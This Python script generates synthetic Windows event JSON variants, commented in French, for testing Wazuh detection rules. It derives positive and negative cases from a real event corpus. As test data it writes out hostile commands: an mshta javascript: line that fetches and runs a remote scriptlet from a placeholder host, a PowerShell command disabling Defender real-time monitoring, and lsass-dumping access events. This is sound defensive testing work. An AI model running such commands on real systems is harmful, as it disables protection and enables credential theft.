#!/usr/bin/env python3
"""Génère detection/test/synthetic/*.json : variantes SYNTHÉTIQUES d'événements réels du corpus (un seul champ modifié),
pour tester ce que le corpus ne contient pas (accès lsass malveillant, mshta, négatifs). Ce ne sont PAS des événements réels."""
import copy, json, os
C = 'detection/corpus'; OUT = 'detection/test/synthetic'; os.makedirs(OUT, exist_ok=True)
def load(p): return json.load(open(f'{C}/{p}'))
def variant(base, name, note, _system=None, _drop=(), **edits):
    d = copy.deepcopy(load(base)); e = d['data']['win']['eventdata']
    for k, v in edits.items(): e[k] = v
    for k in _drop: e.pop(k, None)
    for k, v in (_system or {}).items(): d['data']['win']['system'][k] = v
    d['_note_corpus'] = 'SYNTHETIQUE (derive de %s) : %s' % (base, note)
    json.dump(d, open(f'{OUT}/{name}.json', 'w'), indent=2, ensure_ascii=False)
B = '\\\\'  # un séparateur tel qu'il apparaît dans les champs Wazuh (backslash doublé)
lsass = 'benign/100101-lsass-access-svchost-cryptsvc-BENIGN.json'
variant(lsass, 'syn-100101-lsass-dump-0x1fffff', "accès lsass malveillant (source hors chemins système, 0x1fffff)", sourceImage=f'C:{B}Users{B}lab{B}dump.exe', grantedAccess='0x1fffff')
variant(lsass, 'syn-100101-lsass-0x1010', "accès lsass 0x1010", sourceImage=f'C:{B}Users{B}lab{B}dump.exe', grantedAccess='0x1010')
variant(lsass, 'syn-100101-NEG-defender', "source MsMpEng : ne doit pas déclencher", sourceImage=f'C:{B}Program Files{B}Windows Defender{B}MsMpEng.exe', grantedAccess='0x1fffff')
variant(lsass, 'syn-100101-NEG-other-target', "cible autre que lsass : ne doit pas déclencher", targetImage=f'C:{B}Windows{B}System32{B}notepad.exe', sourceImage=f'C:{B}Users{B}lab{B}dump.exe', grantedAccess='0x1fffff')
rd = '100107-signed-binary-proxy-rundll32.json'
variant(rd, 'syn-100107-mshta-javascript', "mshta + javascript: (motif du blocage Defender, jamais vu dans Sysmon)", originalFileName='MSHTA.EXE', image=f'C:{B}Windows{B}System32{B}mshta.exe',
        commandLine=f"mshta.exe javascript:a=(GetObject('script:https://example.invalid/x.sct')).Exec();close();")
variant(rd, 'syn-100107-NEG-rundll32-control', "rundll32 légitime (Control_RunDLL) : ne doit pas déclencher", commandLine=f'rundll32.exe  shell32.dll,Control_RunDLL desk.cpl')
p = '100104-defender-protection-disabled.json'
for tag, cmd, note in [('true', 'powershell.exe -Command "Set-MpPreference -DisableRealtimeMonitoring $true"', "variante $true"),
                        ('NEG-zero', 'powershell.exe -Command "Set-MpPreference -DisableRealtimeMonitoring 0"', "remise en marche : ne doit pas déclencher")]:
    variant(p, f'syn-100104-{tag}', note, commandLine=cmd, parentImage=f'C:{B}Windows{B}explorer.exe', parentCommandLine=f'C:{B}Windows{B}explorer.exe')
w = '100109-wmi-process-creation.json'
variant(w, 'syn-100109-NEG-system', "WMI sous NT AUTHORITY\\SYSTEM : ne doit pas déclencher", user=f'NT AUTHORITY{B}SYSTEM')
variant('100100-encoded-powershell.json', 'syn-100100-NEG-no-blob', "-e sans blob base64 : ne doit pas déclencher", commandLine='powershell.exe  -e  abc')
# --- verdict Defender : variantes du 1117 RÉEL (mshta, action Remove) ---
D = 'defender/defender-1117-action-remove-mshta.json'
for act in ['Quarantine', 'Clean', 'Block']:
    variant(D, f'syn-100110-{act.lower()}', f"libellé {act} (documentation Microsoft, non observé) : menace contenue", **{'action Name': act})
for act in ['Allow', 'No action', 'User defined', 'LibelleInconnu']:
    variant(D, f'syn-100111-{act.lower().replace(" ", "-")}', f"action {act} : menace non contenue (par défaut)", **{'action Name': act})
variant(D, 'syn-100111-champ-absent', "champ action Name absent : doit tomber dans le cas par défaut", _drop=['action Name'])
variant(D, 'syn-100112-1118', "1118 (échec de l'action, sévérité WARNING attendue par la native 62125)", _system={'eventID': '1118', 'severityValue': 'WARNING'}, **{'error Description': 'The operation failed.'})
variant(D, 'syn-NEG-1119', "1119 : natif 62126 niveau 14, aucune règle 1001xx", _system={'eventID': '1119', 'severityValue': 'WARNING'})
for sev in ['INFORMATION', 'WARNING']:
    variant(D, f'syn-100113-1121-{sev.lower()}', f"1121 (ASR bloqué), sévérité {sev}", _system={'eventID': '1121', 'severityValue': sev})
    variant(D, f'syn-100114-5013-{sev.lower()}', f"5013 (Tamper Protection), sévérité {sev}", _system={'eventID': '5013', 'severityValue': sev})
# --- 100104 : événement #19 réel, parent explorer.exe (masque 92027 levé) : natives 92007-92015 atteignables
variant('100104-defender-protection-disabled.json', 'syn-100104-parent-explorer', "parent explorer.exe : 92027 ne masque plus", parentImage=f'C:{B}Windows{B}explorer.exe', parentCommandLine=f'C:{B}Windows{B}explorer.exe')
print('synthétiques :', sorted(os.listdir(OUT)))
